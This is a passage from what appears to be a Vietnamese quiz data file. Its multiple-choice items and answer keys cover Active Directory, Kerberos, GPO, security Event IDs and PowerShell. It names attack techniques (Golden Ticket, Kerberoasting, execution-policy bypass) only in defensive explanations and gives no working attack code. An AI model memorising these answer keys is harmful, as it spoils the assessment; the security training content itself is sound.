          'Tài khoản krbtgt hết hạn; đặt lại mật khẩu trên cả hai DC',
          'Chính sách mật khẩu quá chặt; giảm độ dài tối thiểu trong GPO'],
         0,
         {'ok': 'Mã lỗi 8524 nghĩa là sao chép thất bại vì không tra cứu được DNS, thường do thiếu hoặc sai bản ghi CNAME dạng GUID của DC nguồn, hoặc DC đích dùng sai máy DNS. Bước đầu là `dcdiag /test:dns` và `nslookup` các bản ghi tương ứng.',
          'B': 'Mất Schema Master gây lỗi khi sửa schema chứ không phải lỗi DNS khi sao chép thông thường. Chiếm vai trò bằng `ntdsutil` là biện pháp cuối cùng và không liên quan mã 8524.',
          'C': 'krbtgt không có hạn dùng mật khẩu như tài khoản thường, và đổi mật khẩu không sửa được tra cứu DNS. Thông báo cũng không nhắc tới xác thực Kerberos.',
          'D': 'Chính sách mật khẩu không khoá DC. Máy DC xác thực với nhau bằng tài khoản máy có mật khẩu tự xoay, và thông báo chỉ rõ nguyên nhân là DNS.'}),
    ]),
    ('Mục 2 – Kerberos', [
        ('M3 · Pre-authentication · Nhận biết',
         '**Pre-authentication** trong bước AS-REQ của Kerberos có tác dụng gì?',
         ['Chứng minh client biết khoá của user bằng timestamp mã hoá',
          'Gửi mật khẩu rõ qua kênh TLS để KDC so khớp băm',
          'Dịch vụ đích xác nhận thời hạn service ticket với KDC',
          'KDC đồng bộ giờ cho máy client trước khi cấp TGT'],
         0,
         {'ok': 'Với pre-auth, client gửi timestamp được mã hoá bằng khoá dẫn xuất từ mật khẩu; KDC giải mã được mới trả AS-REP. Nhờ vậy người lạ không thể xin dữ liệu mã hoá bằng khoá của user để bẻ khoá offline.',
          'B': 'Kerberos không gửi mật khẩu rõ; thứ gửi đi là dữ liệu mã hoá bằng khoá dẫn xuất từ mật khẩu. Do đó bước này không cần TLS để bảo vệ mật khẩu.',
          'C': 'Việc xác nhận vé dịch vụ thuộc về bước AP-REQ giữa client và dịch vụ, không phải pre-auth ở AS-REQ. Pre-auth xảy ra trước khi có bất kỳ vé nào.',
          'D': 'KDC không đồng bộ giờ cho client. Nó chỉ so timestamp với giờ của mình và từ chối nếu lệch quá ngưỡng (mặc định 5 phút), còn đồng bộ giờ là việc của dịch vụ thời gian Windows.'}),
        ('M3 · TGT và krbtgt · Nhận biết',
         'TGT do KDC cấp cho người dùng được mã hoá bằng khoá của tài khoản nào?',
         ['Tài khoản `krbtgt` của domain',
          'Tài khoản của chính người dùng',
          'Tài khoản máy của DC đang phục vụ',
          'Tài khoản dịch vụ sở hữu SPN đích'],
         0,
         {'ok': 'TGT được niêm phong bằng khoá của `krbtgt`, tài khoản đặc biệt mà chỉ các KDC trong domain biết. Client giữ TGT nhưng không đọc/sửa được; đó cũng là lý do ai có băm krbtgt thì giả mạo được TGT (Golden Ticket).',
          'B': 'Khoá của người dùng dùng để mã hoá session key trả về cùng TGT trong AS-REP, không dùng niêm phong chính TGT. Nếu TGT mã hoá bằng khoá user thì KDC phải tra lại user ở mỗi lần dùng.',
          'C': 'Mọi DC trong domain dùng chung khoá krbtgt (được sao chép), nên TGT hợp lệ ở mọi DC của domain. Khoá không gắn với tài khoản máy của từng DC.',
          'D': 'Khoá của tài khoản dịch vụ niêm phong service ticket (TGS) chứ không phải TGT. TGT dùng để xin vé dịch vụ cho bất kỳ SPN nào, không giới hạn một dịch vụ.'}),
        ('M3 · Service ticket và SPN · Thông hiểu',
         'Vì sao bất kỳ người dùng domain nào cũng **xin được** service ticket của một SPN, kể cả khi họ không có quyền dùng dịch vụ đó?',
         ['KDC chỉ xác thực, việc cho truy cập do dịch vụ quyết định',
          'KDC kiểm tra ACL của dịch vụ trước khi cấp vé',
          'Vé dịch vụ chỉ là bản sao của TGT',
          'Dịch vụ phát vé cho client trước, KDC xác nhận sau'],
         0,
         {'ok': 'Kerberos tách xác thực và phân quyền: KDC chỉ xác thực (TGT hợp lệ) và cấp vé mã hoá bằng khoá của tài khoản dịch vụ. Dịch vụ đọc PAC trong vé rồi tự quyết định cho vào hay không. Đây là điều kiện cho Kerberoasting.',
          'B': 'KDC không đọc ACL của dịch vụ để cấp vé; quyết định truy cập nằm ở dịch vụ. Nếu KDC từ chối theo ACL thì Kerberoasting đã không khả thi.',
          'C': 'Service ticket là vé khác, mã hoá bằng khoá của tài khoản sở hữu SPN, và KDC dùng SPN trong TGS-REQ để chọn khoá. Nó không phải bản sao của TGT.',
          'D': 'Dòng chảy luôn bắt đầu từ client: client xin vé từ KDC rồi mang tới dịch vụ ở bước AP-REQ. Dịch vụ không phát vé trước cho client.'}),
        ('M3 · Kerberos và NTLM · Thông hiểu',
         'Người dùng truy cập `\\\\192.168.1.20\\data` (bằng địa chỉ IP) thay vì `\\\\fs01.example.com\\data`. Vì sao thường dẫn đến NTLM?',
         ['Địa chỉ IP không khớp SPN nào đã đăng ký',
          'SMB không hỗ trợ Kerberos',
          'KDC chỉ cấp vé cho tên NetBIOS ngắn',
          'Windows tắt Kerberos khi cùng mạng LAN'],
         0,
         {'ok': 'Kerberos cần một SPN như `cifs/fs01.example.com` để biết cấp vé cho tài khoản nào. Địa chỉ IP không có SPN, nên client lùi về NTLM (không xác thực hai chiều, dễ bị relay). Vì vậy nên truy cập bằng FQDN.',
          'B': 'SMB hỗ trợ Kerberos tốt; truy cập bằng tên máy cho ra service ticket `cifs/...`. Chỉ khi dùng IP hoặc thiếu SPN mới lùi về NTLM.',
          'C': 'KDC cấp vé theo SPN, trong đó có dạng FQDN đầy đủ. Không có quy tắc chỉ nhận tên NetBIOS ngắn.',
          'D': 'Vị trí mạng không ảnh hưởng lựa chọn giao thức. Windows ưu tiên Kerberos nếu xin được vé, bất kể client và máy chủ có cùng LAN hay không.'}),
        ('M3 · Lệch giờ Kerberos · Vận dụng',
         'Máy chủ thành viên báo `KRB_AP_ERR_SKEW` khi người dùng đăng nhập; đồng hồ máy chủ này chậm 8 phút so với DC. Cách khắc phục đúng và bền vững?',
         ['Đồng bộ giờ qua chuỗi domain bằng `w32tm /resync`',
          'Tăng dung sai đồng hồ lên 60 phút trong Default Domain Policy',
          'Tắt pre-authentication của người dùng',
          'Chặn cổng `88` để chuyển người dùng sang NTLM'],
         0,
         {'ok': 'Dung sai mặc định của Kerberos là 5 phút; lệch 8 phút bị từ chối. Cách bền vững là đồng bộ giờ qua dịch vụ Windows Time: máy thành viên lấy giờ từ DC, DC lấy từ PDC Emulator của forest, PDC Emulator lấy từ NTP tin cậy. Dùng `w32tm /resync` để ép đồng bộ.',
          'B': 'Có thể nới dung sai, nhưng 60 phút làm yếu khả năng chống phát lại vé và che giấu sự cố đồng hồ. Cách chuẩn vẫn là sửa nguồn giờ.',
          'C': 'Tắt pre-authentication làm tăng nguy cơ AS-REP Roasting và không giải quyết lệch giờ với dịch vụ. Lỗi vẫn xuất hiện ở bước xác thực với máy chủ.',
          'D': 'Chặn cổng `88` buộc dùng NTLM yếu hơn, đồng thời bỏ lợi ích Kerberos. Đó là hạ cấp bảo mật chứ không phải sửa lỗi đồng hồ.'}),
        ('M3 · Phân tích vé Kerberos · Phân tích',
         'Sau khi truy cập `\\\\192.168.1.20\\data`, chạy `klist` trên máy trạm thấy kết quả dưới đây. Kết luận hợp lý nhất?\n\n```\nCached Tickets: (1)\n#0>  Client: an @ EXAMPLE.COM\n     Server: krbtgt/EXAMPLE.COM @ EXAMPLE.COM\n     KerbTicket Encryption Type: AES-256-CTS-HMAC-SHA1-96\n```',
         ['Có TGT nhưng không có vé `cifs/...`; SMB dùng NTLM',
          'Truy cập thất bại hoàn toàn vì thiếu service ticket',
          'KDC từ chối cấp vé dịch vụ vì AES-256 bị tắt',
          'TGT bị đánh cắp và dùng lại ở máy khác nhau'],
         0,
         {'ok': 'Danh sách chỉ có TGT, không có vé `cifs/...` dù người dùng đã mở được thư mục. Điều đó cho thấy xác thực không dùng Kerberos: truy cập bằng IP không có SPN nên lùi về NTLM; có thể kiểm tra bằng sự kiện 4624 với gói xác thực NTLM.',
          'B': 'Dữ liệu không nói truy cập thất bại; đề bài chỉ nói người dùng đã truy cập thư mục. Thiếu vé `cifs` chỉ chứng tỏ không dùng Kerberos cho phiên đó.',
          'C': 'KDC không từ chối vì AES-256: TGT đang dùng đúng AES-256. Không có vé `cifs` là do client không xin được vé cho tên là địa chỉ IP, không phải vì kiểu mã hoá.',
          'D': 'Chỉ có một TGT trong bộ nhớ là bình thường trước khi dùng dịch vụ Kerberos nào. Không có dấu hiệu đánh cắp nếu chưa có thêm sự kiện lạ trên DC.'}),
    ]),
    ('Mục 3 – Group Policy (GPO)', [
        ('M3 · Thứ tự LSDOU · Nhận biết',
         'Thứ tự áp dụng GPO mặc định là gì, và khi hai GPO xung đột cùng một cài đặt thì GPO nào có hiệu lực?',
         ['Local, Site, Domain, OU; GPO áp dụng sau thắng',
          'Domain, Site, Local, OU; GPO áp dụng trước thắng',
          'OU, Domain, Site, Local; GPO ở OU thắng',
          'Site, Local, OU, Domain; GPO có tên đứng trước thắng'],
         0,
         {'ok': 'Thứ tự LSDOU: Local, Site, Domain, rồi OU (OU lồng thì từ ngoài vào trong). GPO áp dụng sau ghi đè GPO trước khi cùng cài đặt, nên GPO gắn ở OU gần máy nhất thường thắng, trừ khi cấp trên đặt Enforced.',
          'B': 'Đảo ngược thứ tự và quy tắc thắng. Local luôn đi trước, và GPO áp dụng sau mới thắng, không phải GPO cấp cao nhất.',
          'C': 'OU được áp sau cùng chứ không đầu tiên, và việc thắng không phụ thuộc thời điểm máy đọc từ DC. Máy trạm áp theo thứ tự quy định của chính sách.',
          'D': 'Tên GPO không quyết định ưu tiên. Thứ tự link trong cùng một cấp mới quyết định, GPO có link order nhỏ hơn (số 1) được áp sau và thắng.'}),
        ('M3 · Windows LAPS · Nhận biết',
         'Mục đích chính của **Windows LAPS** là gì?',
         ['Đặt mật khẩu quản trị cục bộ duy nhất cho từng máy, tự xoay định kỳ',
          'Sinh mật khẩu 240 ký tự cho tài khoản dịch vụ dùng chung',
          'Chặn chạy tệp thực thi không có chữ ký số trong thư mục tải về',
          'Mã hoá ổ đĩa của máy trạm và lưu khoá khôi phục BitLocker'],
         0,
         {'ok': 'LAPS mỗi máy một mật khẩu quản trị cục bộ ngẫu nhiên, lưu trong AD (có phân quyền đọc) hoặc Entra, và tự đổi theo lịch. Mật khẩu duy nhất từng máy chặn di chuyển ngang kiểu Pass-the-Hash bằng một tài khoản quản trị cục bộ chung.',
          'B': 'Mật khẩu 240 ký tự cho tài khoản dịch vụ là chức năng của gMSA. LAPS xử lý tài khoản quản trị cục bộ chứ không phải tài khoản dịch vụ domain.',
          'C': 'Chặn tệp thực thi không ký thuộc về AppLocker hoặc WDAC. LAPS không kiểm soát việc chạy ứng dụng.',
          'D': 'Mã hoá ổ đĩa và lưu khoá khôi phục là việc của BitLocker. Hai tính năng cùng lưu bí mật trong AD nhưng bảo vệ đối tượng khác nhau.'}),
        ('M3 · Enforced và Block Inheritance · Thông hiểu',
         'OU `Workstations` bật **Block Inheritance**. GPO `Security Baseline` gắn ở domain được đặt **Enforced**. Điều gì xảy ra với máy trong OU đó?',
         ['`Security Baseline` vẫn áp dụng cho máy trong OU',
          '`Security Baseline` bị chặn hoàn toàn bởi OU',
          '`Security Baseline` chỉ áp cho người dùng, máy bị chặn',
          '`Security Baseline` bị huỷ liên kết khỏi mọi máy trong domain'],
         0,
         {'ok': 'GPO Enforced (No Override) không bị Block Inheritance chặn và không bị GPO cấp thấp ghi đè cùng cài đặt. Đây là cách ban quản trị domain bảo đảm đường cơ sở bảo mật vẫn được áp dụng.',
          'B': 'Block Inheritance chỉ chặn các GPO không Enforced. Ngược lại nó không chặn được GPO Enforced.',
          'C': 'Enforced áp dụng cho cả phần cấu hình máy tính và người dùng của GPO. Không có quy tắc chỉ áp phần người dùng.',
          'D': 'Block Inheritance chỉ tác động tới OU đặt cờ, không huỷ liên kết GPO ở domain. Máy ngoài OU đó vẫn nhận GPO bình thường.'}),
        ('M3 · Chính sách mật khẩu và FGPP · Thông hiểu',
         'Vì sao đặt chính sách độ dài mật khẩu trong một GPO gắn vào OU `IT` **không** làm đổi yêu cầu mật khẩu của tài khoản domain trong OU đó, và nên dùng gì?',
         ['Chỉ có hiệu lực ở cấp domain; dùng Fine-Grained Password Policy',
          'GPO ở OU không chứa Password Policy; dùng Local Security Policy trên DC',
          'Kerberos quản lý mật khẩu; không dùng GPO được',
          'Cần khởi động lại forest; dùng Default Domain Controllers Policy'],
         0,
         {'ok': 'Với tài khoản domain, chính sách mật khẩu, khoá tài khoản và Kerberos chỉ được DC lấy từ GPO ở cấp domain (Default Domain Policy). GPO ở OU chỉ ảnh hưởng tài khoản cục bộ của máy. Muốn nhóm đặc biệt (như quản trị viên) mật khẩu dài hơn thì dùng PSO của Fine-Grained Password Policy.',
          'B': 'GPO ở OU vẫn chứa được mục Password Policy nhưng nó chỉ tác động lên tài khoản cục bộ trên máy thuộc OU. Không cần sửa trực tiếp từng DC.',
          'C': 'Kerberos xác thực chứ không đặt quy tắc mật khẩu. Quy tắc nằm ở chính sách tài khoản của domain mà DC áp dụng khi đổi mật khẩu.',
          'D': 'Không cần khởi động lại forest. Default Domain Controllers Policy gắn vào OU của DC nên không đổi chính sách của tài khoản domain.'}),
        ('M3 · Security filtering · Vận dụng',
         'Cần chính sách chặn ghi vào ổ USB (cấu hình **máy tính**) chỉ áp cho nhóm máy `Laptops-Sales`. Cách cấu hình đúng?',
         ['Đặt Security Filtering chỉ gồm nhóm máy `Laptops-Sales`',
          'Thêm nhóm người dùng `Sales` vào Security Filtering',
          'Tạo WMI filter theo tên người dùng, gắn vào gốc domain',
          'Đặt Enforced ở gốc domain, tắt User Configuration cho Sales'],
         0,
         {'ok': 'Security filtering quyết định đối tượng nhận GPO. Cấu hình máy tính chỉ áp khi tài khoản máy có quyền Read và Apply group policy, nên nhóm lọc phải chứa tài khoản máy `Laptops-Sales`; bỏ Authenticated Users để loại các máy khác.',
          'B': 'Cấu hình máy tính áp dụng cho tài khoản máy chứ không phải người dùng. Nhóm người dùng `Sales` không chứa tài khoản máy nên GPO sẽ không áp.',
          'C': 'WMI filter lọc theo thuộc tính của máy (ví dụ phiên bản hệ điều hành), không lọc theo người dùng đăng nhập. Gắn ở gốc domain vẫn dễ áp nhầm máy khác.',
          'D': 'Enforced chỉ buộc GPO không bị ghi đè hoặc chặn, nó làm GPO áp rộng hơn chứ không thu hẹp. Tắt User Configuration cũng không làm thay đổi đối tượng nhận cấu hình máy tính.'}),
        ('M3 · Phân tích gpresult · Phân tích',
         'GPO `Block USB` chặn ghi USB được áp cho nhóm `Sales-Users` (nhóm **người dùng**), nhưng USB vẫn ghi được. `gpresult /r /scope computer` cho kết quả dưới đây. Nguyên nhân và cách sửa?\n\n```\nThe following GPOs were not applied because they were filtered out\n    Block USB\n        Filtering:  Denied (Security)\n```',
         ['Tài khoản máy không thuộc nhóm lọc; thêm nhóm máy vào Security Filtering',
          'Block Inheritance chặn ở OU `Workstations`; bật Enforced',
          'Máy chưa làm tươi chính sách; đợi 90 phút hoặc khởi động lại',
          'WMI filter đánh giá sai phiên bản hệ điều hành; sửa truy vấn'],
         0,
         {'ok': 'Dòng `Denied (Security)` cho biết GPO bị loại vì security filtering: tài khoản máy không thuộc nhóm có quyền Apply. Cấu hình máy tính cần đối tượng lọc là máy; hoặc dùng cài đặt User Configuration nếu muốn lọc theo nhóm người dùng.',
          'B': 'Nếu do Block Inheritance thì GPO sẽ không xuất hiện trong danh sách hoặc ghi chú khác. Dòng lọc nêu rõ `Denied (Security)` nên nguyên nhân là quyền Apply.',
          'C': 'Chờ làm tươi chỉ giải quyết GPO chưa tải về. Ở đây kết quả đã nêu lý do bị lọc, nên có chờ cũng không đổi.',
          'D': 'WMI filter sẽ hiện `Denied (WMI Filter)` chứ không phải `Denied (Security)`. Chuỗi trong kết quả chỉ ra nguồn lọc là bảo mật.'}),
    ]),
    ('Mục 4 – Event Viewer và Event ID bảo mật', [
        ('M3 · Khoá tài khoản · Nhận biết',
         'Sự kiện Security nào trên DC ghi nhận một tài khoản người dùng **bị khoá (lockout)** và cho biết máy gây khoá?',
         ['`4740`',
          '`4720`',
          '`4672`',
          '`1102`'],
         0,
         {'ok': '`4740` được ghi trên DC khi tài khoản bị khoá và chứa Caller Computer Name, đó là điểm đầu mối để dò máy hoặc dịch vụ đang nhập sai mật khẩu. Kết hợp `4625` hoặc `4771` trên nguồn để truy ra tiến trình lỗi.',
          'B': '`4720` ghi việc tạo tài khoản người dùng mới. Sự kiện này quan trọng khi kẻ tấn công tạo tài khoản bền vững, nhưng không liên quan tới khoá tài khoản.',
          'C': '`4672` xuất hiện khi phiên đăng nhập được cấp đặc quyền nhạy cảm (như SeDebugPrivilege) và hay đi cùng đăng nhập quản trị. Nó không báo khoá tài khoản.',
          'D': '`1102` ghi việc nhật ký Security bị xoá, thường là dấu hiệu xoá dấu vết. Nó cũng không có thông tin về lockout.'}),
        ('M3 · Xoá nhật ký · Nhận biết',
         'Kẻ tấn công xoá nhật ký để che dấu vết. Sự kiện nào cho biết nhật ký **Security** đã bị xoá?',
         ['`1102` trong nhật ký Security',
          '`7045` trong nhật ký System',
          '`4104` trong nhật ký PowerShell',
          '`4776` trong nhật ký Security của DC'],
         0,
         {'ok': '`1102` được ghi như sự kiện cuối cùng trong nhật ký Security vừa bị xoá (nhật ký System là `104`). Nó nêu tài khoản đã xoá, nên phải đẩy nhật ký sang máy thu (WEF/SIEM) để kẻ xâm nhập không xoá mất bằng chứng.',
          'B': '`7045` báo cài dịch vụ mới (hay thấy khi công cụ di chuyển ngang tạo dịch vụ tạm). Nó không nói gì về việc xoá nhật ký.',
          'C': '`4104` lưu mã PowerShell thực thi nhờ script block logging, hữu ích điều tra lệnh độc hại. Nó không báo việc xoá nhật ký.',
          'D': '`4776` ghi DC kiểm tra thông tin xác thực NTLM của một tài khoản, hữu ích phát hiện đăng nhập NTLM. Nó không liên quan tới xoá nhật ký.'}),
        ('M3 · Logon Type · Thông hiểu',
         'Trong sự kiện `4624`, phân biệt đúng giữa các **Logon Type**?',
         ['Type 2 tại chỗ, Type 3 qua mạng, Type 10 Remote Desktop',
          'Type 2 qua mạng, Type 3 tại chỗ, Type 10 tác vụ batch',
          'Type 2 Remote Desktop, Type 3 mở khoá màn hình, Type 10 tại chỗ',
          'Type 2 dịch vụ nền, Type 3 đăng nhập đệm, Type 10 qua mạng'],
         0,
         {'ok': 'Type 2 là Interactive (gõ phím tại máy), Type 3 là Network (truy cập thư mục chia sẻ, SMB), Type 10 là RemoteInteractive (RDP). Ngoài ra Type 4 là batch, 5 là service, 7 là unlock, 11 là cached.',
          'B': 'Đảo nghĩa: Type 3 mới là qua mạng, còn Type 4 mới là batch. Nhầm lẫn này làm đọc sai nguồn truy cập khi điều tra.',
          'C': 'Remote Desktop là Type 10, mở khoá màn hình là Type 7. Hai Type này bị xáo trộn nên không đúng.',
          'D': 'Dịch vụ là Type 5, cached là Type 11, và truy cập mạng là Type 3. Cách ghép trong phương án này sai cả ba.'}),
        ('M3 · Nhóm bảo mật 4728 và 4732 · Thông hiểu',
         'Giám sát phát hiện sự kiện `4728` rồi `4732` liên tiếp ngay sau `4720`. Chúng cùng gợi ý điều gì?',
         ['Tài khoản mới được tạo rồi thêm vào các nhóm bảo mật',
          'Tài khoản bị khoá rồi chuyển vào nhóm Protected Users',
          'GPO áp dụng lại và máy tự đưa tài khoản vào nhóm',
          'Tài khoản dịch vụ đổi mật khẩu rồi vào nhóm quản trị'],
         0,
         {'ok': '`4720` là tạo tài khoản; `4728` là thêm thành viên vào nhóm bảo mật toàn cục (global) và `4732` vào nhóm cục bộ. Chuỗi này là dấu hiệu kẻ tấn công tạo tài khoản bền vững và cấp quyền, nhất là khi nhóm là Domain Admins hoặc Administrators.',
          'B': 'Khoá tài khoản sinh `4740`, và AD không tự chuyển tài khoản vào Protected Users. Chuỗi trong câu hỏi mô tả tạo tài khoản và thêm nhóm.',
          'C': 'GPO không tự thêm tài khoản vào nhóm bảo mật của domain; GPO có thể đặt Restricted Groups, nhưng khi đó nguồn thay đổi khác với chuỗi tạo tài khoản. Hơn nữa `4720` đã cho thấy tài khoản được tạo.',
          'D': 'Đổi mật khẩu sinh `4723/4724`, và AD không tự thêm tài khoản vào nhóm quản trị. Chuỗi này không trùng với đổi mật khẩu.'}),
        ('M3 · Get-WinEvent lọc nhật ký · Vận dụng',
         'Cần liệt kê sự kiện khoá tài khoản (`4740`) trong **24 giờ gần nhất** trên DC bằng PowerShell, lọc hiệu quả ngay ở nguồn. Lệnh phù hợp?',
         ['`Get-WinEvent -FilterHashtable @{LogName="Security"; Id=4740; StartTime=(Get-Date).AddHours(-24)}`',
          '`Get-EventLog -LogName Security | Where-Object { $_.Id -eq 4740 } | Select-Object -Last 24`',
          '`Get-WinEvent -LogName Security | Where-Object { $_.Message -like "*4740*" -and $_.Id -gt 24 }`',
          '`Get-ADUser -Filter "LockedOut -eq $true" -Properties LockedOut | Get-WinEvent -Id 4740`'],
         0,
         {'ok': '`-FilterHashtable` đẩy điều kiện LogName, Id, StartTime xuống nguồn nhật ký nên nhanh hơn nhiều so với đọc hết rồi lọc. Đây là cách khuyến nghị cho nhật ký Security lớn.',
          'B': '`Select-Object -Last 24` lấy 24 sự kiện cuối chứ không phải 24 giờ, và `Get-EventLog` đọc toàn bộ nhật ký trước khi lọc nên chậm. Phương án này cũng sai ý thời gian.',
          'C': 'Lọc bằng chuỗi trong Message dễ bắt nhầm, và điều kiện `$_.Id -gt 24` vô nghĩa. Đồng thời lệnh đọc hết nhật ký rồi mới lọc nên không hiệu quả.',
          'D': '`Get-ADUser` trả về đối tượng người dùng chứ không phải dữ liệu để đưa vào `Get-WinEvent`; cú pháp này không lọc sự kiện theo người dùng bị khoá.'}),
        ('M3 · Điều tra RDP brute force · Phân tích',
         'Trích nhật ký Security trên máy chủ `SRV01` (tóm tắt). Kết luận và hành động ưu tiên?\n\n```\n09:12:01 4625 Type=10 Account=Administrator Src=198.51.100.7 Status=0xC000006A\n09:12:03 4625 Type=10 Account=Administrator Src=198.51.100.7 Status=0xC000006A\n  ... (180 sự kiện tương tự)\n09:19:44 4624 Type=10 Account=Administrator Src=198.51.100.7\n09:19:45 4672 Account=Administrator\n09:21:10 4720 Account=svc-backup2 (tạo mới)\n09:21:12 4732 Account=svc-backup2 -> Administrators\n```',
         ['Dò mật khẩu RDP rồi tạo tài khoản quản trị; cô lập máy, đổi mật khẩu',
          'Người dùng quên mật khẩu rồi nhập đúng; hướng dẫn đặt lại mật khẩu',
          'Kerberoasting; đổi mật khẩu tài khoản dịch vụ, chuyển AES-only',
          'Lỗi đồng bộ giờ; chạy `w32tm /resync`'],
         0,
         {'ok': 'Hàng trăm lần `4625` (Type 10, status `0xC000006A` là sai mật khẩu) từ cùng nguồn, rồi `4624` thành công, `4672` đặc quyền, sau đó tạo tài khoản `4720` và thêm vào Administrators `4732` cho thấy brute force RDP đã thành công. Cần cô lập, đổi mật khẩu, xoá tài khoản lạ, và hạn chế RDP (VPN, NLA, MFA).',
          'B': 'Người dùng thật không thể gây hơn 180 lần sai trong vài phút từ một địa chỉ ngoài. Việc tạo tài khoản mới và thêm vào Administrators còn cho thấy hành vi duy trì quyền truy cập.',
          'C': 'Kerberoasting sinh sự kiện `4769` trên DC, không sinh `4625` Type 10 trên máy chủ RDP. Mẫu log ở đây là dò mật khẩu RDP.',
          'D': 'Lệch giờ gây lỗi Kerberos chứ không tạo hàng trăm lần sai mật khẩu và đăng nhập thành công sau đó. Phản ứng này bỏ qua tài khoản quản trị lạ vừa xuất hiện.'}),
    ]),
    ('Mục 5 – PowerShell quản trị và điều tra', [
        ('M3 · Cmdlet AD · Nhận biết',
         'Cmdlet nào liệt kê thành viên của nhóm `Domain Admins`, kể cả thành viên thuộc nhóm lồng bên trong?',
         ['`Get-ADGroupMember -Identity "Domain Admins" -Recursive`',
          '`Get-ADUser -Identity "Domain Admins" -Properties MemberOf`',
          '`Get-ADComputer -Filter * -SearchBase "CN=Domain Admins"`',
          '`Get-LocalUser -Name "Domain Admins" | Get-LocalGroupMember`'],
         0,
         {'ok': '`Get-ADGroupMember` lấy thành viên của nhóm AD, thêm `-Recursive` để mở rộng cả nhóm lồng nhau. Cần chạy định kỳ để phát hiện thành viên lạ trong nhóm đặc quyền.',
          'B': '`Get-ADUser` làm việc với tài khoản người dùng chứ không phải nhóm, và `MemberOf` cho biết người dùng thuộc nhóm nào, tức chiều ngược lại.',
          'C': '`Get-ADComputer` liệt kê đối tượng máy tính, không phải thành viên nhóm. `-SearchBase` cũng phải là một đường dẫn DN của container hợp lệ.',
          'D': '`Get-LocalUser` chỉ xem tài khoản cục bộ trên máy hiện tại và không biết nhóm domain. Nhóm `Domain Admins` do AD quản lý.'}),
        ('M3 · Script block logging · Nhận biết',
         'Tính năng **PowerShell script block logging** ghi sự kiện nào, và có ích gì khi điều tra?',
         ['`4104`, ghi nội dung mã PowerShell đã thực thi',
          '`4624`, ghi phiên đăng nhập PowerShell từ xa',
          '`7045`, ghi việc cài dịch vụ PowerShell mới',
          '`4688`, ghi từng lệnh gõ vào cửa sổ PowerShell'],
         0,
         {'ok': '`4104` trong `Microsoft-Windows-PowerShell/Operational` lưu văn bản script block mà engine thực thi, thường là dạng đã giải mã, nên lộ rõ lệnh tải về hoặc mã độc bị làm rối. Bật bằng GPO "Turn on PowerShell Script Block Logging".',
          'B': '`4624` là đăng nhập chung, không chứa nội dung lệnh. Tính năng này ghi mã chứ không ghi phiên đăng nhập.',
          'C': '`7045` ghi cài đặt dịch vụ trong nhật ký System. Nó không liên quan tới nội dung script PowerShell.',
          'D': '`4688` ghi việc tạo tiến trình và dòng lệnh của tiến trình nếu bật audit, nhưng nó không ghi từng lệnh gõ bên trong phiên PowerShell hay mã đã được giải mã.'}),
        ('M3 · Execution policy · Thông hiểu',
         'Vì sao **Execution Policy** của PowerShell không được xem là ranh giới bảo mật?',
         ['Dễ bị bỏ qua bằng `-ExecutionPolicy Bypass`',
          'Chỉ có hiệu lực với Windows Server',
          'Mã hoá toàn bộ script khi lưu',
          'Chỉ áp dụng cho tài khoản SYSTEM'],
         0,
         {'ok': 'Execution Policy là cơ chế tiện lợi để tránh chạy nhầm script, không phải kiểm soát an ninh: có thể đổi bằng tham số, chạy mã từ chuỗi hay từ bộ nhớ. Muốn thật sự kiểm soát cần AppLocker/WDAC cùng Constrained Language Mode.',
          'B': 'Execution Policy có trên cả máy trạm lẫn máy chủ Windows, và có các giá trị như Restricted, RemoteSigned. Nó chỉ không phải ranh giới bảo mật nên không đáng tin để chặn kẻ tấn công.',
          'C': 'Execution Policy không mã hoá script, nó chỉ quyết định tệp nào được chạy theo chữ ký hoặc nguồn gốc. Nội dung script vẫn đọc được bình thường.',
          'D': 'Chính sách áp dụng cho người dùng và máy theo phạm vi (MachinePolicy, UserPolicy, Process, CurrentUser, LocalMachine), không riêng SYSTEM. Vấn đề là khả năng bị bỏ qua.'}),
        ('M3 · CLM và JEA · Thông hiểu',
         '**Constrained Language Mode** khác **JEA** như thế nào?',
         ['CLM hạn chế tính năng ngôn ngữ nguy hiểm; JEA giới hạn cmdlet theo vai trò',
          'CLM giới hạn cmdlet theo vai trò; JEA chặn .NET và COM cục bộ',
          'CLM và JEA là hai tên của cùng một tính năng',
          'CLM mã hoá script khi lưu; JEA ghi script block vào nhật ký'],
         0,
         {'ok': 'CLM giới hạn ngôn ngữ (không cho gọi .NET, COM, `Add-Type` tuỳ ý), thường do WDAC/AppLocker ép. JEA là cổng quản trị từ xa: định nghĩa vai trò (`.psrc`) và phiên (`.pssc`) để người dùng chỉ chạy đúng các lệnh được duyệt, bằng tài khoản ảo có đặc quyền.',
          'B': 'Hai vai trò bị đảo: JEA mới là phiên từ xa chạy theo vai trò, còn CLM mới hạn chế .NET và COM. Cách mô tả này đổi chỗ chức năng.',
          'C': 'Chúng là hai tính năng khác nhau và dùng bổ sung nhau. Một tính năng giới hạn ngôn ngữ, tính năng kia giới hạn lệnh được phép theo vai trò.',
          'D': 'Cả hai đều không mã hoá script. Việc ghi nội dung vào nhật ký là chức năng của script block logging, một tính năng giám sát độc lập.'}),
        ('M3 · Rà soát tài khoản AD · Vận dụng',
         'Cần liệt kê tài khoản người dùng **đang bật** nhưng **không đăng nhập hơn 90 ngày** để đề xuất vô hiệu hoá. Lệnh phù hợp?',
         ['`Get-ADUser -Filter {Enabled -eq $true} -Properties LastLogonDate | Where-Object { $_.LastLogonDate -lt (Get-Date).AddDays(-90) }`',
          '`Get-LocalUser | Where-Object { $_.Enabled -eq $false -and $_.LastLogon -lt (Get-Date).AddDays(-90) }`',
          '`Get-ADGroupMember "Domain Users" -Recursive | Where-Object { $_.PasswordLastSet -gt (Get-Date).AddDays(-90) }`',
          '`Get-ADComputer -Filter {Enabled -eq $true} -Properties LastLogonDate | Where-Object { $_.LastLogonDate -lt 90 }`'],
         0,
         {'ok': 'Lọc người dùng đang bật, lấy `LastLogonDate` (cần `-Properties` vì mặc định không trả) rồi so với 90 ngày trước. LastLogonDate là bản sao đồng bộ nên hơi trễ nhưng đủ để rà soát tài khoản bỏ hoang.',
          'B': '`Get-LocalUser` chỉ thấy tài khoản cục bộ, không phải domain, và điều kiện `Enabled -eq $false` lấy tài khoản đã tắt, ngược yêu cầu.',
          'C': '`Get-ADGroupMember` trả đối tượng nhóm viên với ít thuộc tính, và điều kiện lấy mật khẩu đổi trong 90 ngày là ngược ý, không đo lần đăng nhập.',
          'D': '`Get-ADComputer` liệt kê máy tính, không phải người dùng. So `LastLogonDate -lt 90` cũng sai kiểu dữ liệu vì ngày được so với số.'}),
        ('M3 · Phân tích script block · Phân tích',
